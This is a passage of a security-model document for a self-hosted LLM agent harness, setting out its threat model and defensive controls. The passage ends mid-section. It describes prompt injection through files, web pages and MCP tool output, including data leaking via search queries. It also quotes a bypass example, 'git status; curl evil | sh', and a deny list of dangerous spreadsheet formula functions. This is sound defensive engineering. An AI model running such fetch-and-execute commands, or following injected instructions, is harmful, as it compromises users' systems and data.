# Security model

## Threat model

The harness has to stay safe when:

1. **The model is adversarial.** Prompt injection through a file, web page or
   command output can make the model ask for *anything*. Every tool input is
   treated as attacker-controlled.
2. **Users are mutually untrusted.** Operators must not be able to see or
   affect each other's sessions, approvals, keys or budgets.
3. **Credentials leak.** Tokens show up in logs, shell history and screenshots.
4. **Replicas fail mid-run.**

5. **MCP servers are third-party code.** Their tool names, descriptions,
   schemas, annotations and results are untrusted.
6. **Browsers visit hostile sites** while signed in to the web UI (CSRF, XSS).

Out of scope: a malicious administrator, a compromised identity provider, and
kernel escapes from a container. Use `sandbox.runtime: runsc` (gVisor) or the
Firecracker executor if that last one matters to you.

## Controls

### Execution isolation
* The Docker sandbox runs each command in a fresh container with
  `--network none` (unless `sandbox.network` says otherwise; see *Sandbox
  network access*), `--read-only`, `--cap-drop ALL`,
  `--security-opt no-new-privileges`, pid, memory and CPU limits, a nofile
  ulimit, a non-root UID, and only the session workspace mounted. A `noexec`
  tmpfs is mounted for `/tmp`.
* No server environment variables reach tools. Both executors pass an explicit
  minimal environment, and `TestLocalScrubsEnv` checks this.
* A timeout kills the container itself (`docker rm -f`), not just the CLI.
* **Kubernetes** (`sandbox.mode: kubernetes`): one pod per command with no
  service-account token, non-root UID, read-only root filesystem, all
  capabilities dropped, seccomp `RuntimeDefault`, resource limits and an
  optional RuntimeClass (gVisor/Kata). The namespace should enforce the
  `restricted` Pod Security Standard, and the server refuses to start if the
  namespace has no NetworkPolicy (see `deploy/kubernetes/sandbox.yaml`, which
  ships a default-deny policy and a namespace-scoped Role). The policy only
  isolates pods if the cluster's network plugin enforces NetworkPolicy, and
  each command runs in a new pod, so the plugin must also block a new pod's
  traffic until its policy is in place. Calico does (CI tests it); some
  plugins ignore NetworkPolicy (kind's default kindnet), and some apply it
  only after the pod has started (kube-network-policies, which leaves each
  pod about a second online). The server can see that the policy exists,
  not that it is enforced: check by running a pod in the namespace that
  tries to reach the internet as soon as it starts. Pods are deleted after each command and a reaper removes
  orphans.
* **Firecracker** (`sandbox.mode: firecracker`): one microVM per command with a
  separate guest kernel, no network interface at all, a read-only rootfs, and
  the workspace copied in and out over vsock. The guest is treated as hostile:
  the host only extracts regular files and directories, rejects absolute,
  `..`, backslash and NUL names, never follows symlinks, strips setuid bits and
  caps total size and entry count. Run it under the jailer (chroot, namespaces,
  non-root uid) in production.
* `sandbox.mode: local` gives **no isolation** and logs a warning at startup.
  Use it for development only.
* Give the server access to Docker through a socket proxy that allows only the
  container APIs (see `deploy/docker-compose.yaml`) or a rootless daemon.
  Access to the raw Docker socket is equivalent to root.

### File access
* All file tools go through `os.Root`, which the OS enforces: `..`, absolute
  paths and symlinks pointing outside the workspace fail. The tests cover all
  three, plus writes through symlinks.
* Read and write size caps apply. Search uses RE2, which runs in linear time,
  so there's no ReDoS.

### Workspace file transfer
* Workspace files are written by the agent, so the transfer endpoints treat
  them as untrusted. Paths are validated (no `..`, absolute paths, backslashes
  or NUL) and then opened through `os.Root`, so a symlink the agent planted
  can't be read or written through. Listings don't follow symlinks, and
  archives skip them.
* Downloads are only ever regular files, sent as `application/octet-stream`
  attachments with `Content-Security-Policy: default-src 'none'; sandbox` and
  nosniff. An `evil.html` in the workspace can't run as a page on the
  harness origin.
* Uploads write to a new temporary file and rename it into place. An existing
  symlink or hard link at the target is replaced, not written through, and a
  failed upload leaves the old file intact. setuid, setgid, sticky and
  world-write bits are stripped.
* Uploaded archives accept only regular files and directories (no symlinks,
  hard links or devices), with byte (`max_workspace_bytes`) and entry limits.
  The CLI uses the same extractor for `download-all`, into a directory that
  must not exist yet, and `download` never overwrites a local file.
* Upload size is capped by `max_upload_bytes`; other routes keep the smaller
  `max_body_bytes`. Transfers get a 30-minute read/write window instead of the
  normal server timeouts.
* Reads need session read access; writes need run access (owners, or admins
  for any session). Cookie-authenticated uploads pass the usual CSRF checks.
  Writes are refused while a run or approval is pending, and hold the session
  lease so a run can't start mid-upload. Every transfer is audited.

### Network egress
* `http_fetch` is off by default. When it's enabled, it works only from an
  explicit host allowlist, and every connection is checked *at dial time*
  against loopback, RFC 1918, link-local (cloud metadata), CGNAT, ULA, NAT64
  and similar ranges, which defeats DNS rebinding. Redirects are re-checked,
  credentials in URLs are rejected, and environment proxies are ignored
  because they would bypass the IP check.

### Sandbox network access
`sandbox.network` is `none` by default. `bridge` gives commands unrestricted
access (Docker and Kubernetes only). `proxy` (Docker, Kubernetes and
Firecracker) lets commands reach only `sandbox.egress.allowed_hosts` on
`allowed_ports` (default 443):
* **No route out.** Docker sandboxes join `sandbox.egress.docker_network`,
  which the server refuses to use unless it is `internal`, has IPv6 off and
  gives the host no address (`com.docker.network.bridge.inhibit_ipv4`), so a
  command can reach neither the internet, nor services on the Docker host,
  nor Docker's DNS forwarding. The only thing on that network is the
  `egress-relay` container, which forwards to the proxy port and nothing
  else, so the harness API stays unreachable. Kubernetes sandboxes keep the
  namespace's default-deny policy plus one exception, TCP 3128 to the server
  pods (`deploy/kubernetes/sandbox-egress.yaml`); they get no DNS, since the
  server hands them the proxy's IP. Firecracker VMs still get no network
  device: the guest agent brings up loopback only and relays the command's
  proxy connections over vsock to a socket that exists only while the
  command runs, private to that VM's directory, on which the server serves
  the proxy itself (no TCP listener is opened). A command whose project
  turned network access off gets `--network none` (Docker), no proxy grant
  (Kubernetes) or no relay and no socket (Firecracker).
* **Signed, per-command grants.** Each command's `HTTP(S)_PROXY` URL carries
  a grant signed with a key derived from the token pepper: session, user,
  expiry (the command timeout plus two minutes) and, for projects that
  narrow the list, the hosts it may reach. Any replica's proxy can check it,
  and a command can't widen it. Requests without a valid grant get 407.
  A command can read its own grant (and print it into the session), so
  bind `sandbox.egress.listen` to an interface only the relay or the sandbox
  pods can reach rather than a public one; a leaked grant still reaches only
  the allowed hosts, and only until it expires. On
  Docker the grant is passed to the container through the docker CLI's
  environment, never its command line.
* **Checks on every request.** CONNECT and plain-HTTP requests are allowed
  only when the host matches the admin list (`*.example.com` matches
  subdomains, not the apex), the project's list if it has one, and an
  allowed port. The proxy resolves names itself and dials only public
  addresses (the same rules as `http_fetch`, checked at connect time, so DNS
  rebinding and allowed names pointing at internal addresses don't work),
  never chains to another proxy, strips `Proxy-Authorization` before
  forwarding, caps connections per command (`max_connections`) and closes
  idle tunnels after 5 minutes and every connection when the grant expires.
* **Projects can only narrow.** A project's network setting is checked
  against the admin list when saved (each entry must be covered by an admin
  entry) and again by the proxy on every request.
* **Audit.** The first allowed and the first blocked attempt per command and
  host are recorded as `sandbox.egress_allowed` / `sandbox.egress_blocked`
  with the user, session, host, port and reason. At most 100 entries are
  written per command, so a command probing many hosts can't flood the log;
  beyond that a warning is logged once.

### MCP servers
* Only administrators can add servers (config file). Tools are namespaced
  `mcp__<server>__<tool>`, sanitized and length-capped, and can never replace a
  built-in tool. `allowed_roles` hides a server's tools from other roles
  entirely; an optional `tools` allowlist limits what is exposed.
* Descriptions are stripped of control and bidi-override characters and
  truncated; schemas must be object schemas under 64 KiB; results are capped
  and prefixed with a notice that they are untrusted data.
* `readOnlyHint` is ignored unless `trust_annotations: true`, so MCP tools need
  approval by default. The policy engine never lets a `"*"` allow rule or a
  permissive `policy.default` auto-allow an MCP tool: an allow rule must name
  it (e.g. `mcp__github__get_*`).
* Tool lists are read once per server. A server that is unreachable at startup
  is retried in the background (backoff from 15 s up to 5 min); when it
  connects, its tools are added and an `mcp.server_connected` audit event
  lists them. A server that connected is never re-listed, so a compromised
  server can't swap a tool's description or schema mid-session. Set
  `required: true` to refuse to start without a server instead.
* **stdio** servers run in a fresh container per connection: `--network none`
  unless `network: bridge`, read-only rootfs, all capabilities dropped,
  `no-new-privileges`, uid 65534, resource limits, no workspace mount. Secrets
  from `env_from` go through the docker CLI's environment (`-e NAME`), never
  its argv, and no other server environment is passed. Running on the host
  requires the explicit `allow_unsandboxed` development flag.
* **HTTP** servers must use HTTPS (plain HTTP only on loopback). Credentials go
  in `headers_env`, never the URL, and redirects are refused so secret headers
  cannot be sent to another origin.
* The client offers no sampling or elicitation, so a server cannot make the
  harness call a model or prompt a user. Failed calls are not retried, because
  tools may not be idempotent; the connection is re-established on the next
  call.

### Tool policy and approvals
* The policy is ordered allow/ask/deny rules, scoped by tool, argument regex
  and role, with built-in deny tripwires evaluated first.
* An allow rule that matches a `bash` pattern **doesn't apply** if the command
  contains shell control operators (`; & | \` $( > <` or a newline). This
  closes the classic bypass where `allow: git status*` would approve
  `git status; curl evil | sh`.
* A session's `auto_approve` can only turn `ask` into `allow`. It can never
  override `deny`.
* `git_push` and `create_pull_request` are guarded: only a rule naming them
  exactly can allow them. A `*` allow rule or `policy.default: allow` turns
  into `ask` for them.
* Approvals are durable rows that can be decided exactly once
  (compare-and-set), can only be decided by the session owner or an admin, and
  are audited. An approval that times out counts as a denial.
* The default system prompt tells the model that tool output is data, not
  instructions. This is defense in depth only; the controls above don't depend
  on the model following it.

### Identity and access
* **SSO:** OIDC authorization-code flow with PKCE (S256), a nonce, and
  single-use server-side state with a 10-minute expiry. The ID token's
  signature, issuer, audience and expiry are checked by `go-oidc`. Unverified
  emails are rejected. `allowed_domains` can restrict sign-ins by domain.
* **Account binding:** the first login binds an account to the IdP's
  (issuer, subject) pair. A different IdP identity that claims the same email
  is refused, which blocks cross-IdP takeover.
* **Role mapping:** roles come from IdP groups, the most privileged mapping
  wins, and they're re-synced at every login. `default_role: ""` denies users
  with no mapped group.
* **CLI login:** the CLI uses an RFC 8252 loopback redirect. Only a one-time
  login code valid for 2 minutes travels in the URL, and the CLI exchanges it
  over a POST. Session tokens never appear in URLs or browser history.
* **Tokens:** 256-bit random values with an identifiable prefix (`olh_k_` /
  `olh_s_`) so secret scanners can spot them. Only
  HMAC-SHA256(pepper, token) is stored. The pepper is a server-side secret
  (`auth.token_pepper_env`, at least 32 bytes) that never touches the
  database, so a leaked database can't be used to test guessed or stolen
  tokens offline. A slow password KDF isn't used: tokens already carry 256
  bits of entropy, and every request would pay for it. Rotating the pepper
  invalidates every token.
  API keys expire (90 days by default and at most, `auth.api_keys.max_days`).
  Disabling a user or changing their role revokes all of their tokens
  immediately.
* **RBAC:** permissions are checked for every route. A resource owned by
  someone else returns **404, not 403**, so its existence doesn't leak. Admins
  can't change their own role or disable themselves.

### Two-step sign-in (MFA)
* **Modes** (`auth.mfa.mode`, config file only, so a taken-over admin
  session can't lower it): `off` (no second factors: earlier factors are
  ignored, the MFA routes answer 404), `optional` (the default: people
  turn it on by adding a factor, after which their sign-ins ask for it and
  their sessions are re-checked) or `required` (everyone). A sign-in's
  second factor comes from the identity provider or from the harness:
  * **SSO:** with `mfa: auto` (default) a sign-in whose ID token lists an
    `amr` value from `mfa_amr` (default `mfa`) or an `acr` value from
    `mfa_acr` counts, at its `auth_time` (a future `auth_time` is ignored).
    `otp` or `pwd` alone don't count. `mfa: token` refuses sign-ins without
    it (audited as `auth.mfa_missing`); `mfa: harness` always asks for the
    harness's factor. `mfa_acr_values` asks the IdP for MFA.
  * **The harness's own factors:** passkeys (WebAuthn via go-webauthn; the
    relying party is the host of `server.public_url`, which must be https or
    localhost; a sign-in counter that goes backwards is refused as a cloned
    authenticator) and authenticator apps (TOTP, RFC 6238, SHA-1, 6 digits,
    30 s, one step of drift each way; a code's time step can't be used
    again). TOTP secrets and passkey credentials are sealed with the data
    key; give `encryption.key_env` in production.
  * **Recovery codes:** 10 single-use codes (50 bits each), stored as
    HMAC(pepper, user, code), shown once.
* **Challenge:** after the first step the browser gets a 10-minute,
  single-use challenge in an HttpOnly, `SameSite=Strict` cookie
  (`__Host-olh_mfa` over https). Only its HMAC is stored. POSTs to it are
  rate-limited per IP and checked for a same-origin `Origin`. The
  challenge remembers where the sign-in came from (browser, CLI loopback
  port or code page) so the session or login code is issued only after the
  second step.
* **Lockout:** 5 wrong answers end a challenge; 10 wrong answers in a row
  pause the person's checks for 15 minutes (`auth.mfa_locked`). Successes
  reset the count.
* **First factor, trust on first use:** someone with no factor sets one up
  right after the first step (`required`) or from any of their sessions
  (`optional`), so whoever controls a first step (an SSO account or a
  leaked API key) at that point can claim it. After that, adding a factor
  needs a recent check. Require MFA before handing out access, or let the
  IdP provide MFA.
* **Re-checks:** sessions record when and how MFA was met. With `required`,
  admin changes (non-GET routes needing `users:manage` or `audit:read`), creating API keys
  and changes to one's own factors or recovery codes need a check from the
  last `auth.mfa.recent` (15 minutes). API keys can't do a check: they get
  `mfa_sign_in` for these, except admin changes when
  `auth.api_keys.admin_actions` is on. The web UI re-checks with a dialog;
  an SSO sign-in can re-check with `prompt=login&max_age=0`.
  With `optional`, the same re-checks apply to the sessions of people who
  have a factor, including sessions opened before they added it (adding a
  first factor counts as that session's check); API keys aren't
  re-checked. With `off` there are none.
* **API keys:** a key is a single factor, so `auth.api_keys` can turn keys
  off, limit them to roles and cap their lifetime (90 days by default).
  Keys that no longer fit are refused at use, not deleted. Signing in to
  the web UI with a key still needs the second factor when MFA is required
  or on for that person.
* **Resets:** an admin reset (`DELETE /v1/admin/users/{id}/mfa`, itself
  re-checked) removes factors and recovery codes and ends the person's
  sessions. Changes to factors, recovery codes and resets send a security
  email people can't turn off. SCIM doesn't change factors.
* The last factor can't be removed while MFA is required; with `optional`
  removing it turns MFA off for that person and deletes their recovery
  codes. Exports list factors without their secrets.

### Web UI
* Static files embedded in the binary with their own CSP: `script-src 'self'`,
  no inline scripts or styles, no `eval`, no third-party origins,
  `frame-ancestors 'none'`, `base-uri 'none'`.
* All model, tool and user content is rendered with `textContent`. A test
  fails the build if any UI module (`ui/*.js`, `ui/views/*.js`) contains an
  HTML sink such as `innerHTML`, inline styles, `javascript:` URLs or browser
  storage. Links built from data accept only same-origin paths and fragments.
* `Permissions-Policy` blocks camera and geolocation, and the microphone
  unless voice input is on (then only for the UI's own origin).
* UI preferences (theme, hidden sidebar items, rail state) are stored on the
  server (`/v1/me/prefs`, a JSON object of at most 16 KiB), never in
  `localStorage`, so nothing sensitive persists in the browser.
* The UI file server sends no directory listings.
* The browser holds a login session (never an API key) in an `HttpOnly`,
  `SameSite=Strict` cookie, `Secure` with the `__Host-` prefix over HTTPS.
  Signing in with an API key exchanges it for a session; the key is not kept.
* Cookie-authenticated requests that change state must pass Go's
  `CrossOriginProtection` (`Sec-Fetch-Site`/`Origin`) **and** a double-submit
  CSRF token (`X-CSRF-Token` header equal to the `olh_csrf` cookie). Bearer
  token clients are unaffected. A cookie can only carry a session token.
* Browser SSO binds the OIDC `state` to the browser with a short-lived cookie,
  so a login started elsewhere can't be completed in a victim's browser.
* Logging out revokes the session server-side, not just the cookie.
* Streamed model text is appended with `textContent` like everything else.
  The CLI strips control characters from model and tool output so a model
  can't inject terminal escape sequences.

### API hardening
* Strict JSON decoding (unknown fields are rejected), a body size limit, and
  bounds on every user-supplied list and string.
* Security headers on every response: nosniff, `X-Frame-Options: DENY`, a
  restrictive CSP, `Cache-Control: no-store`, and HSTS when serving over TLS.
* Server timeouts are set (ReadHeader, Read, Write and Idle) to resist
  slowloris attacks. SSE lifts the write deadline only for its own response.
* Logs contain the path only: no query strings (which carry OIDC codes), no
  headers (which carry tokens), and no prompts. Provider errors never include
  request headers.
* Every query is parameterized. No SQL is ever built from input.

### Releases and images
* Release builds come only from `vX.Y.Z` tags on commits that are on `main`,
  in a workflow whose actions are pinned to commits and which uses no build
  caches. Binaries are static and reproducible. A merge to `main` that
  changes `VERSION` is tagged by `tag-release.yml` (the only workflow with
  `contents: write` outside the release's publish job), which starts the
  release on that tag, so every release is still signed as
  `release.yml@refs/tags/vX.Y.Z`; started any other way, the release refuses
  a ref that isn't a tag.
* `SHA256SUMS` is signed with Sigstore (keyless, GitHub OIDC); every archive
  has a build provenance attestation; an SPDX SBOM is attached.
* Images are scanned with Trivy before they are pushed (the release fails on
  a fixable critical vulnerability), then cosign-signed by digest with SBOM
  and provenance attestations. CI builds and scans every image on each push,
  and scans the Dockerfiles and Kubernetes manifests for misconfigurations.
* Base images are pinned by digest and come from public.ecr.aws (Docker's
  official images) and gcr.io; Dependabot keeps them, the actions and the
  dependencies current. The LangChain bridge's Python dependencies are
  locked with hashes.
* The server images run as non-root (10001, or 65532 on distroless) and work
  with a read-only root filesystem. The bridge image refuses to start
  without a `BRIDGE_SECRET` of at least 32 characters. The sandbox image
  runs as nobody.
* `.dockerignore` allowlists keep `harness.yaml`, `.env`, databases,
  workspaces and `.git` out of image build contexts.

### Secrets handling
* Config files hold no secrets. `*_env` fields name environment variables, and
  `${VAR}` expansion works only in the database DSN.
* Every `*_env` field must be a valid environment variable name; a secret
  pasted there by mistake fails validation with an error that names the field
  but never echoes the value. The provider registry, OIDC, Redis and
  Kubernetes setup fail at startup if a referenced variable is empty, again
  without printing what was configured.
* The CLI stores its token at `~/.config/llm-open-harness/credentials.json`
  with mode `0600`, and refuses non-HTTPS servers except on localhost.

### Audit log integrity and streaming
* Each audit entry carries a sequence number and an HMAC-SHA256 link over its
  fields (action, actor, target, plaintext details, IP, time) and the previous
  entry's link. The key is derived from the token pepper, which never touches
  the database, so someone with only database access can't edit, insert or
  remove an entry without breaking the chain. Writes lock the chain's head row
  in the same transaction, so replicas can't fork it. `POST
  /v1/admin/audit/verify` and `harness-server audit verify` recompute it.
* Retention deletes old entries only together with a checkpoint (the last
  deleted entry's number and link), so the remaining chain still verifies.
  Entries an audit stream hasn't delivered yet are never deleted.
* Limit: someone who rewrites the head row can hide the removal of the newest
  entries. Audit streams cover this: the external copy carries each entry's
  number and link, so a gap or reused number is visible there.
* Streams deliver from a per-stream cursor with a lease (one replica per
  stream), in order and at least once. Webhooks require https (http only to
  loopback), never follow redirects, and can carry a bearer token and an
  HMAC-SHA256 signature over the timestamp and body. Syslog uses TLS 1.2+ with
  optional client certificates; plain TCP is allowed only to loopback. Files
  are opened without following symlinks, mode 0600. Delivery errors shown to
  admins name only the status or failure kind, never the URL, token or
  response body.
* Streamed events contain personal data (actor email, IP) and opened details,
  which is why only encrypted transports are allowed to remote destinations.

### Backups
* Backups are tar.gz streams encrypted with a separate backup key
  (`backup.key_env`, refused if it equals the data key) using the same
  chunked AES-256-GCM stream as stored files: every chunk is authenticated and
  the last one is marked, so a changed, reordered or truncated backup is
  refused. Values already sealed with the data key stay sealed inside, so
  neither key alone reveals that data.
* The header records the data key's id and a check value derived from the
  token pepper (not the pepper); a restore with the wrong data key or pepper
  stops before touching anything.
* Restore only goes into a new, empty database and empty directories. Table
  and column names from the archive are checked against the schema before any
  SQL is built. Files are written through `os.Root`, so archive paths and
  symlinks can't leave the restore directory; workspace set-id and sticky bits
  are dropped; the library and baselines never hold links.
* Files are read through `os.Root` and checked to be the file that was
  listed, so a sandboxed command swapping a workspace file for a symlink while
  a backup runs can't pull in a file from outside the workspace root.
* SQLite is snapshotted with `VACUUM INTO` a private temporary directory
  (removed afterwards); the directory target writes mode 0600 files via a
  temporary name and rename. S3 uploads are SigV4-signed with payload hashes,
  aborted on failure, and S3 error messages are not echoed.

### Sensitive-data guard
* Every model provider and the embedding model are wrapped by the guard
  (`internal/guard`), outermost, so nothing reaches a model, cloud or local,
  without passing it: Chat and Code, subagents, scheduled runs, compaction
  summaries, the vision describer and indexing. Callers can't skip it.
* Detection uses RE2 regular expressions (linear time, no backtracking) with
  keyword prefilters and an in-memory cache keyed by the policy and an
  HMAC of the text under a random per-process key. Administrator patterns are limited in number, length and keywords,
  and a regex that matches empty text is refused at startup.
* Masked values become `[secret <id>: <label>]` / `[masked <id>: <name>]`,
  where `<id>` is a truncated HMAC-SHA256 of the value with a key derived
  from the token pepper (domain-separated). Placeholders are stable across
  requests, runs and replicas, and reveal nothing about the value. Each run
  keeps its own in-memory map from placeholder to value; it is never stored.
* With `guard.restore_in_files` (default on), placeholders in `write_file`
  and `edit_file` inputs are replaced by the real values just before the
  tool runs in the sandbox. Shell, network, MCP, Git and every other tool get
  the placeholder. A model with `bash` can read such a file back and send it
  on wherever the sandbox network allows: turn the option off, or keep
  `sandbox.network: none` / a narrow `proxy` allowlist, where that matters.
* Blocked text typed by a user, uploads, project files and memories are
  refused (422) before they are stored; blocked content arriving any other
  way (tool output, web pages, files) is withheld from the model with a note.
  `allow_sensitive` only lets through content set to `warn`, never `block`.
* Team overrides: the strictest of a user's overriding teams wins per
  category; if overrides can't be read, the server's policy applies.
  Embeddings always use the server's policy.
* The audit log records `guard.mask`, `guard.warn`, `guard.block` (once per
  user, value and action, keyed by that HMAC), `guard.refused` and `team.guard`,
  with labels and counts only, never the value.
* Limits: pictures can't be checked, model reasoning is passed back
  unchanged (providers require it), and stored conversations keep what users
  wrote (use `encryption.key_env`). Detection is pattern-based: it misses
  secrets in unusual formats and can mask harmless look-alikes.

### Encryption at rest
* Set `encryption.key_env` to encrypt user data in the database, library
  files and the change-tracking baselines on disk with AES-256-GCM. Generate
  a key with `openssl rand -hex 32`. Encryption is off unless `key_env` is
  set.
* Encrypted in the database: message content (prompts, replies, tool calls
  and tool output), session events, approvals (input, subject and the
  decision reason), queued messages, compaction summaries (Code sessions and
  Chat), session titles
  and settings (system prompt, verify commands), projects (name,
  description, instructions, memory, settings), library items (name,
  description, prompt text, file hash), schedules (name, prompt, last error)
  and audit log details. Each value is bound to its table, column and row,
  so a ciphertext copied elsewhere fails authentication instead of being
  shown.
* Encrypted on disk: library files, in 64 KiB chunks with a per-file key and
  each chunk bound to its position, so chunks can't be reordered, dropped or
  cut off; a file is authenticated in full before it is served, and is bound
  to its owner and item. Baseline copies and manifests (which include file
  names) are bound to their session and path.
* **Not encrypted:** files in session workspaces (the agent works on them
  directly); user emails and names (needed to sign in); API key names;
  preferences; and structural fields such as ids, models, cron expressions,
  time zones, statuses, sizes and timestamps, plus the audit log's action,
  actor, target and IP. Keep the workspace volume on encrypted storage, and
  use database encryption at rest as well.
* If `key_env` is set but the variable is empty or not a valid key, the
  server refuses to start, without printing the value; it never falls back
  to writing plaintext. Logs show only an 8-character key id.
* Data written before encryption was enabled stays readable. To rotate, put
  the new key in `key_env` and the old one in `previous_key_envs`, then run
  `harness-server reencrypt` with the servers stopped. It re-seals plaintext
  and old-key data in the database, library files and baselines with the
  current key, and is safe to re-run. It fails, naming the row or counting
  the files, if any data can't be read with the configured keys; that data
  is left as it is. Remove the old key only after it completes without
  errors.
* Re-sealing replaces values in place: earlier plaintext or old-key
  ciphertext can remain in free database pages, the WAL and backups. Run
  `VACUUM` (SQLite, Postgres) or `OPTIMIZE TABLE` (MySQL) afterwards, and
  rotate or expire backups taken before encryption was enabled.
* Search decrypts and matches on the server: each user's newest 2,000
  sessions, messages, projects and library items are searched; older ones
  are not. A value no configured key can open is never shown: reading it is
  an error (audit entries stay listed with their details withheld).
* Losing the key loses the encrypted data. Back it up separately from the
  database.

### Projects, memory and the library
* Project **instructions and memory are written only by users**, through the
  API or UI. The agent can read them (they are part of the system prompt,
  memory framed as possibly out-of-date notes) but has no tool to change
  them, so a malicious file or web page can't plant instructions that
  persist into later sessions.
* Projects, library items and schedules belong to one user; other users get
  404. Admins can list and disable schedules but **can't read another user's
  library**.
* Library files live under `library.root/<user id>`, opened with `os.Root`;
  names are validated (no separators, no dot files) and size and count are
  capped. Copying a file into a session holds the workspace lease, so it
  can't race a running agent.
* Search escapes `%`, `_` and the escape character in user input and returns
  only the caller's data unless an admin explicitly asks for everything.

### Chat
* **Owner only.** Chats, their attachments, chat projects, knowledge files and
  memories belong to one user; everyone else, admins included, gets 404.
  Message content, attachments and knowledge files are sealed at rest.
* **Read-only chat shares.** The owner (and only the owner) can share a chat
  with named, active users. They can read its messages (every branch) and
  download attachments bound to its messages; every write route, the
  branch selector, the share list and unsent uploads stay 404 for them.
  Administrators get no access of their own. Shares are audited
  (`chat.share`, `chat.unshare`), capped at 50 per chat and removed with
  the chat. Search only ever covers the caller's own chats, including for
  administrators searching every user's sessions.
* **MCP tools in Chat.** Only servers with `mcp_servers[].chat: true` are
  offered, and only to roles in their `allowed_roles`; a call to any other
  tool name is refused. Each call goes through the same policy as coding
  sessions (a blanket `*` allow never covers MCP tools). "ask" records a
  pending approval with the call's arguments (sealed at rest) and waits for
  the chat's owner: shared readers and administrators can't see or decide
  it, a decision is accepted once, and the call is skipped after
  `chat.mcp_approval_timeout` or when the answer stops. At most 20 calls per
  answer, output is capped at 64 KB and treated as untrusted (memories can't
  change later in that answer). `chat.mcp` audits the tool and outcome,
  never the arguments or output; `chat.approval` audits decisions.
* **Rendering.** Model answers are Markdown rendered by building DOM nodes
  with `textContent`; no model text is ever parsed as HTML. Images in answers
  become links and are never loaded (no tracking pixels or data exfiltration
  through image URLs), and links only allow `http:`, `https:` and `mailto:`,
  open in a new tab with `noopener noreferrer` and no referrer.
* **Attachments.** Pictures are recognised from their bytes (PNG, JPEG, GIF,
  WebP). Documents (PDF; Word, Excel and PowerPoint, current and 97-2003,
  macro-enabled files and templates included; OpenDocument; RTF; EPUB; .eml
  and Outlook .msg; HTML; text) are read on upload by the built-in Go reader
  (`internal/docs`, partly ported from lounge-mcp-server). Files are never
  run: macros, embedded objects and pictures inside documents are ignored.
  Sizes are bounded (20 MB a file, 64 MB unzipped, 2 million characters of
  text, one minute per file); the compound-file reader behind the 97-2003
  formats and .msg bounds every sector chain by the file's own size and
  checks for loops, and tests feed it damaged files. Password-protected
  files are refused. Anything else is refused. With
  `chat.attachments.libreoffice` (off by default) .doc/.xls/.ppt files are
  converted by headless LibreOffice instead: one at a time, in a private
  temporary folder with its own profile, without the server's environment
  and killed after 45 seconds; run the server without outbound network if
  you turn it on, since documents can link to outside files.
  Downloads carry a `sandbox` CSP and `nosniff`; only pictures show inline,
  PDFs download, and other documents download as
  `application/octet-stream`, so an uploaded web page can't run in the app.
  Document text is framed as untrusted data in prompts.
* **Web search** (`chat.web_search`: SearXNG, Brave or Tavily). Off unless
  configured, and then only for messages where the user turns Search on.
  Only the query goes to the configured endpoint (redirects aren't
  followed, answers are size-capped, results are reduced to plain text and
  http(s) URLs); the API key comes from an env var. Results and pages are
  framed as untrusted, memories can't change in an answer that read them,
  and pages are read through the same public-only fetcher as linked pages.
  Result URLs join the fetch allowlist for that chat: the search service
  chose them, not the model, so they can't carry chat data out. Searches
  are audited as `chat.web_search` (never the query).
* **Web search and attachments in coding sessions.** `web_search` is off
  unless `agent.web_search` is set, and then offered only for messages sent
  with Search on (default off in each session) and not disabled for the
  session or project. It runs on the server, outside the sandbox and its
  egress rules, so a prompt injection could put workspace data in a query:
  that is why it is opt-in twice. Results are framed as untrusted; at most
  10 searches per run. Attached files are workspace paths, opened through
  the workspace root (no escapes), size-capped, and read only while the
  workspace is held (no run can change them meanwhile). Pictures are stored
  by path, not bytes, and re-read with a size cap and a type check for each
  request; document text and vision descriptions are framed in tags whose
  closing tag is escaped.
* **Skills** (`skills`, also used by coding sessions). A skill is text the
  user (or an administrator) chose to give their models, so it is
  instructions, not untrusted data; that is why sharing is controlled:
  skills are private to their owner, only administrators share them, and
  an owner's edit unshares a shared skill until an administrator shares it
  again. Skill files are text only (binary files are dropped on import),
  bounded in size and count, and sealed at rest. Zips and GitHub archives
  are read in memory, never unpacked to disk, with limits on the compressed
  and unpacked size and the entries; links, devices and paths with `..`
  or absolute paths are never kept. GitHub installs are administrator-only,
  need a full commit id (a branch or tag could change after review), go
  only to api.github.com and its codeload.github.com download (no other
  redirect is followed), and the optional token is never sent to the
  download host. Each install is audited with its origin. Scripts are off
  unless `skills.scripts.enabled`, which config validation allows only with
  an isolating sandbox (docker, kubernetes or firecracker) and network none
  or proxy; script runs never get an egress grant, so they have no network.
  The script must be a file of the skill, every argument is shell-quoted,
  runs are capped per answer and audited (`skill.script`). In coding
  sessions `run_skill_script` goes through the policy like `bash`.
* **Artifacts** (`chat.artifacts`). Nothing a model writes as an artifact
  runs. Markdown is built with DOM nodes like answers, code is text, and SVG
  is shown only through `<img>` from a blob URL, where browsers run no
  scripts and fetch nothing. Mermaid source is drawn by a vendored Mermaid
  (pinned by version and SHA-256, checked by a test) inside
  `/ui/frame/diagram.html`, served with the CSP `default-src 'none';
  script-src 'self'; sandbox allow-scripts`: an opaque origin with no
  cookies, storage, network or access to the page, framed only by the app
  (`frame-ancestors 'self'`; the rest of the UI stays `DENY`). The page
  accepts replies only from that frame's window, and Mermaid's SVG is again
  shown only as an image. SVG is parsed strictly on save (one `<svg>` root,
  no DOCTYPE, so no entity expansion), and downloads, library and project
  copies and exports are cleaned by an allowlist that drops scripts, event
  handlers, `foreignObject`, external `href`s and CSS that loads anything.
  Downloads carry `Content-Disposition: attachment` and a sandbox CSP.
  Titles and content are sealed at rest and re-encrypted on key rotation;
  artifacts are deleted with their chat and on offboarding. Readers of a
  shared chat see them read-only; edits and saves are owner-only and
  audited (`chat.artifact.edit`, `chat.artifact.save`, never the content).
  Only validation messages reach the model; database errors are logged.
  Artifact content given back to the model is marked as data, not
  instructions.
  Word, Excel, PowerPoint and PDF downloads are written in-process by
  pure-Go writers (`internal/office`): no external program, no network, and
  no macros, scripts, external images, OLE objects or remote templates in
  the output. Links are written only for http, https and mailto URLs.
  Spreadsheet text is stored as inline text, never as a formula; formulas
  are checked on save against an allowlist of calculation functions
  (refusing WEBSERVICE, HYPERLINK, INDIRECT, CALL, RTD, INFO, CELL, unknown
  names, DDE `|` and external references `[…]`), and CSV output prefixes
  text that starts with `= + - @`, tab or carriage return with `'`.
  Markdown parsing is linear-time and depth-bounded, sheets are capped
  (sheets, rows, columns, cells, text and formula length), PDFs at 3000
  pages, and at most `chat.artifacts.converters` conversions run at once
  (others wait 30 seconds, then get 503). An optional `pdf_font` is read
  once at startup (at most 30 MB, TrueType outlines only) and refused when
  its OS/2 embedding bits forbid embedding or subsetting; only the glyphs a
  PDF uses are embedded.
* **Vision model** (`chat.vision`). When set, a vision model reads pictures
